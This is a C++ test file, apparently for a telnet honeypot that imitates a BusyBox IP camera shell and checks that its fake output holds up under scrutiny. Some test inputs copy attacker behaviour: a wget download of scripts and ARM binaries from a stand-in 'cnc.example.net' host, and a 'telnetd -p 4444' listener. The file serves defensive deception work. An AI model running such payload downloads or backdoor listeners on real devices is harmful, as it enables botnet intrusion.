    EXPECT_EQ(run(shell, "echo x > /nx/y; echo $?"),
              "-sh: can't create /nx/y: nonexistent directory\n1\n");
    EXPECT_EQ(run(shell, "echo x > /var/x; echo $?"), "0\n");
}

TEST(TelnetDevice, TheBackgroundPidIsTheProcessThatRan) {
    Shell shell = make_session();
    // ash forks, then the child runs the command: the job notice and $!
    // give the pid it ran as, the first field of its own /proc/self/stat.
    const std::string out = run(shell, "cut -d' ' -f1 /proc/self/stat & echo $!");
    std::vector<std::string> lines;
    for (std::size_t at = 0; at < out.size();) {
        const auto end = out.find('\n', at);
        lines.push_back(out.substr(at, end - at));
        at = end == std::string::npos ? out.size() : end + 1;
    }
    ASSERT_EQ(lines.size(), 3U) << out;
    EXPECT_FALSE(lines[0].empty());
    EXPECT_EQ(lines[1], "[1] " + lines[0]);
    EXPECT_EQ(lines[2], lines[0]);
}

TEST(TelnetDevice, ARunningCommandHasItsOwnProcEntry) {
    Shell shell = make_session();
    EXPECT_EQ(run(shell, "cat /proc/self/comm"), "cat\n");
    // Its entry is there while it runs and gone after.
    std::string pid = run(shell, "cut -d' ' -f1 /proc/self/stat");
    ASSERT_FALSE(pid.empty());
    pid.pop_back();
    EXPECT_EQ(run(shell, "cat /proc/" + pid + "/comm"),
              "cat: can't open '/proc/" + pid + "/comm': No such file or directory\n");
}

// L15: a path the GNU tools quoted for its spaces is named without those
// quotes in the BusyBox error, which supplies its own.
TEST(TelnetDevice, QuotedPathsLoseTheirQuotesInBusyBoxErrors) {
    Shell shell = make_session();
    EXPECT_EQ(run(shell, "cat '/tmp/my file'"),
              "cat: can't open '/tmp/my file': No such file or directory\n");
    EXPECT_EQ(run(shell, "md5sum '/tmp/my file'"),
              "md5sum: can't open '/tmp/my file': No such file or directory\n");
}

TEST(TelnetDevice, WhoNamesNoHostWhenThePeerIsUnknown) {
    ShellContext context;
    context.persona = Persona::Busybox;
    context.cwd = "/";
    context.client_address = "";
    context.vfs = device_files();
    arapuca::telnet::start_device_session(context);
    Shell shell(registry(), std::move(context));
    const std::string out = run(shell, "who");
    EXPECT_EQ(out.find("198.51.100"), std::string::npos) << out;
    EXPECT_EQ(out.find(':', out.rfind("  ")), std::string::npos) << out;  // no host:port
}

TEST(TelnetDevice, UptimeAndWhoCountEveryRegisteredLogin) {
    using arapuca::telnet::telnet_sessions;
    // Two other logins, on other peers: this shell is a third user, and
    // who lists all three: the two registered entries and its own pts/0.
    const auto first =
        telnet_sessions().add("root", "198.51.100.1:40001", std::chrono::system_clock::now());
    const auto second =
        telnet_sessions().add("admin", "198.51.100.2:40002", std::chrono::system_clock::now());
    Shell shell = make_session();
    EXPECT_TRUE(std::regex_match(
        run(shell, "uptime"),
        std::regex(
            R"(^ \d\d:\d\d:\d\d up 5 days,  3:\d\d,  3 users,  load average: [0-9.]+, [0-9.]+, [0-9.]+\n$)")))
        << run(shell, "uptime");
    const std::string who = run(shell, "who");
    EXPECT_EQ(3U, lines_of(who).size()) << who;
    EXPECT_NE(who.find("198.51.100.1:40001"), std::string::npos) << who;
    EXPECT_NE(who.find("198.51.100.2:40002"), std::string::npos) << who;
    EXPECT_NE(who.find("203.0.113.7:40000"), std::string::npos) << who;
    // One logout: two users left, and the entry is gone from who.
    telnet_sessions().remove(first);
    EXPECT_NE(run(shell, "uptime").find("  2 users,  load average"), std::string::npos);
    EXPECT_EQ(run(shell, "who").find("198.51.100.1:40001"), std::string::npos);
    telnet_sessions().remove(second);
    // A login that is this session's own peer is not counted twice.
    const auto own =
        telnet_sessions().add("root", "203.0.113.7:40000", std::chrono::system_clock::now());
    EXPECT_NE(run(shell, "uptime").find("  1 users,  load average"), std::string::npos);
    EXPECT_EQ(1U, lines_of(run(shell, "who")).size());
    telnet_sessions().remove(own);
    EXPECT_TRUE(telnet_sessions().list().empty());
}

TEST(TelnetDevice, InterfaceChangesStayForTheSession) {
    Shell shell = make_session();
    // A new address gets its class's mask, a netmask after it wins, and
    // the broadcast follows.
    EXPECT_EQ(run(shell, "ifconfig eth0 10.1.2.3; ifconfig eth0 | grep inet"),
              "          inet addr:10.1.2.3  Bcast:10.255.255.255  Mask:255.0.0.0\n");
    EXPECT_EQ(run(shell,
                  "ifconfig eth0 10.1.2.3 netmask 255.255.255.0; ip -4 addr show eth0 | "
                  "grep inet"),
              "    inet 10.1.2.3/24 brd 10.1.2.255 scope global eth0\n");
    // ip addr add shows as a second address; adding it twice fails.
    EXPECT_EQ(run(shell, "ip addr add 192.0.2.5/24 dev eth0; ip addr show eth0 | grep -c inet"),
              "2\n");
    EXPECT_EQ(run(shell, "ip addr add 192.0.2.5/24 dev eth0; echo $?"),
              "ip: RTNETLINK answers: File exists\n2\n");
    EXPECT_EQ(run(shell, "ip addr del 192.0.2.5/24 dev eth0; ip addr del 192.0.2.5/24 dev eth0"),
              "ip: RTNETLINK answers: Cannot assign requested address\n");
    // A link set down loses UP, and plain ifconfig no longer lists it.
    EXPECT_EQ(run(shell, "ip link set eth0 down; ip link show eth0 | head -n 1"),
              "2: eth0: <BROADCAST,MULTICAST> mtu 1500 qdisc pfifo_fast state DOWN qlen 1000\n");
    EXPECT_EQ(run(shell, "ifconfig | grep -c '^eth0'; ifconfig -a | grep -c '^eth0'"), "0\n1\n");
    EXPECT_EQ(run(shell, "ifconfig eth0 up; ifconfig | grep -c '^eth0'"), "1\n");
}

TEST(TelnetDevice, DateReadsAndSetsTheClock) {
    Shell shell = make_session();
    // -d reads the forms BusyBox takes; the camera's zone is CST, +0800.
    EXPECT_EQ(run(shell, "date -d @0 +%F_%T"), "1970-01-01_08:00:00\n");
    EXPECT_EQ(run(shell, "date -u -d '2026-12-08 10:20:30' +%F_%T"), "2026-12-08_02:20:30\n");
    EXPECT_EQ(run(shell, "date -d 2026.12.08-10:20 +%F_%T"), "2026-12-08_10:20:00\n");
    EXPECT_EQ(run(shell, "date -d 1208102026.05 +%F_%T"), "2026-12-08_10:20:05\n");
    EXPECT_EQ(run(shell, "date -d yesterday; echo $?"), "date: invalid date 'yesterday'\n1\n");
    // Setting it moves the session's clock, which the next date shows.
    EXPECT_EQ(run(shell, "date 010100002030 >/dev/null; date +%Y"), "2030\n");
}

TEST(TelnetDevice, TheLoginReadsEtcProfile) {
    Shell shell = make_session();
    shell.source_login_profile("/etc/profile");
    EXPECT_EQ("4096\n", run(shell, "ulimit -s"));
    EXPECT_TRUE(shell.context().history.empty() ||
                shell.context().history.back().find("profile") == std::string::npos);
}

namespace {

/// The pid ps shows for the process whose line holds `needle`.
std::string pid_in_ps(Shell& shell, const std::string& needle) {
    std::string pid;
    for (const auto& line : lines_of(run(shell, "ps"))) {
        if (line.find(needle) != std::string::npos) {
            std::istringstream in(line);
            in >> pid;
        }
    }
    return pid;
}

/// The pids of twenty background jobs, as $! gives them. The interactive
/// shell also prints each job as "[1] 21580", which is left out.
std::vector<std::string> twenty_job_pids(Shell& shell) {
    std::vector<std::string> pids;
    for (const auto& line : lines_of(run(shell, "for i in $(seq 1 20); do true & echo $!; done"))) {
        if (!line.starts_with("[")) {
            pids.push_back(line);
        }
    }
    return pids;
}

}  // namespace

// M55: two sessions open at once are one kernel to an attacker who compares
// them, so a pid one holds never appears in the other.
TEST(TelnetDevice, TwoSessionsNeverShowTheSamePid) {
    Shell first = make_session();
    Shell second = make_session();
    const std::string second_shell = run(second, "echo $$");
    (void)run(second, "telnetd -p 4444");
    const std::string second_daemon = pid_in_ps(second, "telnetd -p 4444");
    ASSERT_FALSE(second_daemon.empty());
    // Sessions that start together sit three pids apart: twenty jobs in the
    // first walk past the second's shell and daemon.
    const std::vector<std::string> first_pids = twenty_job_pids(first);
    ASSERT_EQ(first_pids.size(), 20U);
    for (const auto& pid : first_pids) {
        EXPECT_NE(pid + "\n", second_shell);
        EXPECT_NE(pid, second_daemon);
    }
    EXPECT_NE(run(first, "echo $$"), second_shell);
}

TEST(PidLease, ASessionThatEndsGivesItsPidsBack) {
    const std::size_t before = arapuca::ssh::PidLease::held_count();
    {
        arapuca::ssh::PidLease one;
        arapuca::ssh::PidLease other;
        EXPECT_TRUE(one.claim(31000));
        EXPECT_TRUE(one.claim(31000));
        EXPECT_FALSE(other.claim(31000));
        EXPECT_TRUE(other.held_by_other(31000));
        EXPECT_FALSE(one.held_by_other(31000));
        EXPECT_EQ(arapuca::ssh::PidLease::held_count(), before + 1);
    }
    EXPECT_EQ(arapuca::ssh::PidLease::held_count(), before);
    arapuca::ssh::PidLease later;
    EXPECT_TRUE(later.claim(31000));
}

// M25/M26: on the camera too, command -v, type, which and running agree.
TEST(TelnetDevice, EveryWayToLookACommandUpAgrees) {
    ShellContext base;
    base.persona = Persona::Busybox;
    base.cwd = "/";
    base.hostname = "LocalHost";
    base.vfs = device_files();
    EXPECT_EQ(arapuca::test::lookup_disagreements([&base] { return Shell(registry(), base); },
                                                  registry().names()),
              std::vector<std::string>{});
}

TEST(TelnetDevice, TypeFindsTheProgramsAshHasNoBuiltinFor) {
    auto shell = make();
    EXPECT_EQ(run(shell, "type env sh busybox"),
              "env is /usr/bin/env\nsh is /bin/sh\nbusybox is /bin/busybox\n");
    EXPECT_EQ(run(shell, "command -v /bin/busybox; type /bin/busybox"),
              "/bin/busybox\n/bin/busybox is /bin/busybox\n");
    EXPECT_EQ(run(shell, "command -v /usr/bin/python3; echo $?"), "127\n");
}

namespace {

/// What is wrong with an applet's answer to --help, or "" when nothing is:
/// the 1.19.4 banner, its usage (egrep and fgrep were built without one),
/// two closing newlines and status 1. test alone takes --help as an
/// expression and prints nothing.
std::string usage_fault(const std::string& applet, const Shell::Result& result) {
    if (applet == "test") {
        return result.output.empty() && result.status == 0 ? "" : "test printed or failed";
    }
    const std::string body = applet == "egrep" || applet == "fgrep" ? "\nNo help available.\n\n"
                                                                    : "\nUsage: " + applet + " ";
    if (!result.output.starts_with("BusyBox v1.19.4 ")) {
        return "no 1.19.4 banner";
    }
    if (result.output.find(body) == std::string::npos) {
        return "no usage";
    }
    if (!result.output.ends_with("\n\n")) {
        return "no blank line at the end";
    }
    return result.status == 1 ? "" : "status is not 1";
}

}  // namespace

// 02-P17: every applet the binary lists answers --help with its 1.19 usage
// and status 1, as bb_show_usage does; test alone takes --help as an
// expression, as POSIX asks.
TEST(TelnetDevice, EveryAppletShowsItsUsageForHelp) {
    auto shell = make();
    const auto applets = lines_of(run(shell, "busybox --list"));
    ASSERT_GT(applets.size(), 70U);
    for (const auto& applet : applets) {
        // At the terminal both streams are one.
        const auto result = shell.execute("busybox " + applet + " --help");
        EXPECT_EQ(usage_fault(applet, result), "") << applet << ":\n" << result.output;
    }
}

TEST(TelnetDevice, BuiltinsRunAsAppletsAnswerAsTheApplet) {
    auto shell = make_session();
    // No operand: the applet's usage, not ash's own words.
    for (const char* applet :
         {"sleep", "busybox printf", "busybox kill", "chattr", "chattr -Q x"}) {
        const auto result = shell.execute(applet);
        EXPECT_TRUE(result.output.starts_with("BusyBox v1.19.4 ")) << applet;
        EXPECT_EQ(result.status, 1) << applet;
    }
    // Typed, printf and kill are still ash's builtins.
    EXPECT_EQ(run(shell, "printf; echo $?"), "-sh: usage: printf FORMAT [ARGUMENT...]\n2\n");
    EXPECT_EQ(run(shell, "busybox kill 31999; echo $?"),
              "kill: can't kill pid 31999: No such process\n1\n");
}

TEST(TelnetDevice, AppletsParseTheirOwnOptions) {
    auto shell = make_session();
    EXPECT_EQ(run(shell, "busybox pwd -x"), "/\n");
    EXPECT_EQ(run(shell, "busybox echo -x"), "-x\n");
    EXPECT_EQ(run(shell, "busybox [[ 1 = 1 ]]; echo $?; busybox [[ 1 = 1 ]; echo $?"),
              "0\n[[: missing ]]\n2\n");
    // printenv takes no options: each word is a name.
    EXPECT_EQ(run(shell, "printenv HOME; printenv -x; echo $?"), "/\n1\n");
    // lsattr and su parse with getopt, so an unknown letter is refused.
    EXPECT_TRUE(run(shell, "lsattr -Z").starts_with("lsattr: invalid option -- 'Z'\nBusyBox"));
    EXPECT_TRUE(run(shell, "su -Z").starts_with("su: invalid option -- 'Z'\nBusyBox"));
}

namespace {

/// Whether an address is a documentation, private or loopback one.
bool reserved_address(const std::string& address) {
    return std::ranges::any_of(
        std::array<std::string_view, 6>{
            "198.51.100.", "192.0.2.", "203.0.113.", "10.", "127.", "192.168."},
        [&address](std::string_view prefix) { return address.starts_with(prefix); });
}

}  // namespace

// 02-P18: wget's length and address come from the URL and the name, so the
// same download looks the same in every session and two downloads differ.
TEST(TelnetDevice, WgetAnswersEachUrlTheSameWay) {
    const auto fetch = [](const std::string& url) {
        auto shell = make_session();
        return run(shell, "cd /tmp; wget " + url + " 2>&1");
    };
    const std::string first = fetch("http://cnc.example.net/bins/x.sh");
    EXPECT_EQ(first, fetch("http://cnc.example.net/bins/x.sh"));
    std::smatch parts;
    ASSERT_TRUE(
        std::regex_match(first,
                         parts,
                         std::regex("Connecting to cnc\\.example\\.net \\(([0-9.]+):80\\)\n"
                                    "x\\.sh {17}100% \\|\\*{31}\\| +([0-9]+)   0:00:00 ETA\n")))
        << first;
    const std::string address = parts[1].str();
    const std::size_t length = std::stoul(parts[2].str());
    EXPECT_TRUE(length >= 700U && length < 3700U) << length;
    EXPECT_FALSE(reserved_address(address)) << address;
    // A name is case blind, as DNS is: the same address.
    EXPECT_NE(fetch("http://CNC.Example.NET/bins/x.sh").find("(" + address + ":80)"),
              std::string::npos);
    // Another file from the same host: the same address, its own length.
    const std::string other = fetch("http://cnc.example.net/bins/y.arm7");
    EXPECT_NE(other.find("(" + address + ":80)"), std::string::npos) << other;
    EXPECT_NE(other.substr(other.find('|')), first.substr(first.find('|')));
}

// Casa Viva front A: admin is in the camera's passwd and group, with no
// sudo group a camera would not have, and ps names admin, not 1000.
TEST(TelnetDevice, AdminIdentityIsCoherent) {
    ShellContext context;
    context.persona = Persona::Busybox;
    context.username = "admin";
    context.cwd = "/";
    context.hostname = "LocalHost";
    context.local_port = 23;
    context.client_address = "203.0.113.7";
    context.client_port = 40000;
    context.vfs = device_files();
    arapuca::telnet::start_device_session(context);
    Shell shell(registry(), std::move(context));
    EXPECT_EQ("uid=1000(admin) gid=1000(admin) groups=1000(admin)\n", run(shell, "id"));
    EXPECT_EQ(std::string::npos, run(shell, "cat /etc/group").find("sudo"));
    const std::string ps = run(shell, "ps");
    EXPECT_NE(std::string::npos, ps.find(" admin ")) << ps;
    EXPECT_EQ(std::string::npos, ps.find(" 1000 ")) << ps;
}

// Sofia fits in the partition df, /proc/mtd and the kernel command line
// all describe: it used to be a 5.6 MB binary in a 2.5 MB partition.
TEST(TelnetDevice, SofiaFitsItsPartition) {
    auto shell = make_session();
    const std::string df = run(shell, "df /usr");
    EXPECT_NE(std::string::npos, df.find("8064")) << df;
    EXPECT_NE(std::string::npos, run(shell, "cat /proc/mtd").find("mtd2: 00800000"));
    EXPECT_NE(std::string::npos, run(shell, "cat /proc/cmdline").find("8192K(user)"));
    EXPECT_EQ("5612184\n", run(shell, "ls -l /usr/bin/Sofia | awk '{print $5}'"));
    // 5612184 bytes is under the 8064 KiB df reports for /usr.
    EXPECT_LT(5612184, 8064 * 1024);
}

// /sys is populated and names the same eth0 ifconfig does.
TEST(TelnetDevice, SysNamesTheSameEth0) {
    auto shell = make_session();
    EXPECT_EQ("00:12:12:5a:8c:4e\n", run(shell, "cat /sys/class/net/eth0/address"));
    EXPECT_EQ("up\n", run(shell, "cat /sys/class/net/eth0/operstate"));
    EXPECT_EQ("0\n", run(shell, "cat /sys/devices/system/cpu/online"));
}

// Ping, stat, clear and tty are applets the firmware has.
TEST(TelnetDevice, SmallAppletsAnswer) {
    auto shell = make_session();
    EXPECT_NE(std::string::npos,
              run(shell, "ping -c2 192.168.1.1").find("64 bytes from 192.168.1.1: seq=0"));
    EXPECT_NE(std::string::npos, run(shell, "ping -c1 192.168.1.99").find("100% packet loss"));
    EXPECT_NE(std::string::npos, run(shell, "stat /etc/passwd").find("regular file"));
    EXPECT_EQ("\x1b[H\x1b[2J\x1b[3J", run(shell, "clear"));
    EXPECT_EQ("/dev/pts/0\n", run(shell, "tty"));
    const std::string list = run(shell, "busybox --list");
    for (const char* applet : {"ping", "stat", "clear", "tty"}) {
        EXPECT_NE(std::string::npos, list.find(std::string("\n") + applet + "\n")) << applet;
    }
}

// A7: the camera's clock is CST (UTC+8), so a file stamped in its
// early morning is still yesterday in UTC. stat must read the stamp
// in the camera's zone, not call it a year old.
TEST(TelnetDevice, StatReadsTheCameraZone) {
    auto shell = make_session();
    const std::time_t tomorrow_cst = std::time(nullptr) + 8L * 3600 + 86400;
    std::tm parts{};
    ASSERT_NE(nullptr, ::gmtime_r(&tomorrow_cst, &parts));
    std::array<char, 32> stamp{};
    ASSERT_GT(std::strftime(stamp.data(), stamp.size(), "%b %e %H:%M", &parts), 0U);
    shell.context().vfs.set_clock(stamp.data(), tomorrow_cst - 8L * 3600);
    ASSERT_TRUE(shell.context().vfs.create_file("/tmp/marca", "x"));
    const std::string shown = run(shell, "stat /tmp/marca");
    EXPECT_NE(std::string::npos,
              shown.find("Modify: " + std::to_string(parts.tm_year + 1900) + "-"))
        << shown;
    EXPECT_NE(std::string::npos, shown.find("+0800")) << shown;
}
